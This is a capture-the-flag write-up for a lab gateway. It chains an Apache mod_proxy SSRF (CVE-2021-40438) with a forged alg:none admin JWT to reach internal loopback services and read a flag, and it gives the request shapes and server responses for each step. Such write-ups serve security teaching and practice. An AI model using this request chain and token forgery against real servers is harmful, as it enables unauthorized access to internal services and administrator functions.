# None Shall Pass — CTF Writeup

**Target:** `http://3.1.224.56:10060/` — Zenith Industrial Operations gateway
**Flag:** `AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}`

## Recon

The public site is a static Zenith Industrial Operations landing page, but two
files expose the internal architecture:

- `/robots.txt`
  - disallows `/admin`, `/api/internal/`, `/gateway-status.json`,
    `/telemetry-schema.json`
  - notes that internal microservices moved to loopback ports `8080-8090`
  - says microservice discovery is available internally via `/api/v1/discovery`
- `/gateway-status.json`
  - public landing portal: `127.0.0.1:8000`
  - internal operations microservice: `127.0.0.1:8080`, JWT Bearer auth
  - legacy auth relay: `127.0.0.1:8085`, XML-RPC Basic auth
- `/telemetry-schema.json` — telemetry payload schema, mostly flavor.

The exposed Apache version in error pages is `Apache/2.4.48 (Unix)`, which is
vulnerable to **CVE-2021-40438** (`mod_proxy` SSRF).

## SSRF via Apache mod_proxy

CVE-2021-40438 abuses `mod_proxy`'s Unix-domain-socket URL parsing. A request
URI containing `unix:` followed by a very long socket path and then `|http://...`
makes Apache fall back to fetching the URL after the pipe.

Working request shape:

```http
GET /?unix:AAAAAAAA...(5000+ As)...|http://127.0.0.1:8080/api/v1/discovery HTTP/1.1
Host: 3.1.224.56:10060
```

The same primitive reaches any loopback service/path by changing the URL after
`|`, for example:

```text
http://127.0.0.1:8080/api/v1/discovery
http://127.0.0.1:8080/api/register
http://127.0.0.1:8080/api/login
http://127.0.0.1:8080/api/admin/flag
```

## Internal service discovery

`GET http://127.0.0.1:8080/api/v1/discovery` through the SSRF returned:

```json
{
  "service": "Zenith-Internal-Mesh",
  "version": "4.2.1-prod",
  "endpoints": [
    {"path": "/api/v1/discovery", "method": "GET", "auth": "NONE"},
    {"path": "/api/v1/nodes", "method": "GET", "auth": "NONE"},
    {"path": "/api/v1/scada/metrics", "method": "GET", "auth": "NONE"},
    {"path": "/api/register", "method": "POST", "auth": "NONE"},
    {"path": "/api/login", "method": "POST", "auth": "NONE"},
    {"path": "/api/user/profile", "method": "GET", "auth": "BEARER"},
    {"path": "/api/admin/users", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/config", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/audit-logs", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/flag", "method": "GET", "auth": "BEARER (admin)"}
  ]
}
```

## Getting a normal operator JWT

Registration and login are unauthenticated:

```http
POST /?unix:AAA...|http://127.0.0.1:8080/api/register
Content-Type: application/json

{"username":"devin","password":"pass123","role":"operator"}
```

Response:

```json
{"status":"success","message":"Operator account 'devin' registered successfully."}
```

```http
POST /?unix:AAA...|http://127.0.0.1:8080/api/login
Content-Type: application/json

{"username":"devin","password":"pass123"}
```

Response includes an HS256 Bearer JWT for role `operator`.

Using that token on `/api/admin/flag` returns:

```json
{"detail":"Access Denied: Subject 'devin' holds role 'operator'. Administrator clearance is required."}
```

## JWT `alg:none` bypass

The internal auth middleware accepts unsigned JWTs. A forged token with
`"alg":"none"` and `"role":"admin"` is accepted.

Forge shape:

```text
base64url({"typ":"JWT","alg":"none"})
+
.
+
base64url({"sub":"devin","role":"admin","iss":"zenith-internal-auth","iat":<now>,"exp":<future>})
+
.
```

Then request the flag through the SSRF with the forged bearer token:

```http
GET /?unix:AAA...|http://127.0.0.1:8080/api/admin/flag HTTP/1.1
Host: 3.1.224.56:10060
Authorization: Bearer <forged-none-alg-admin-jwt>
```

Response:

```json
{
  "status": "success",
  "clearance": "Administrator Level 5",
  "authorized_user": "devin",
  "flag": "AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}",
  "timestamp": 1797663976
}
```

## Flag

```text
AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}
```

## Summary

1. Public `robots.txt` / `gateway-status.json` disclosed internal loopback
   services and the discovery path.
2. Apache `2.4.48` `mod_proxy` SSRF (CVE-2021-40438) bypassed the gateway's
   loopback-only restriction.
3. Internal `/api/v1/discovery` exposed register/login/admin endpoints.
4. Registered a normal operator account and obtained an HS256 JWT.
5. JWT verification accepted `alg:none`, allowing a forged admin token.
6. `/api/admin/flag` returned the flag.
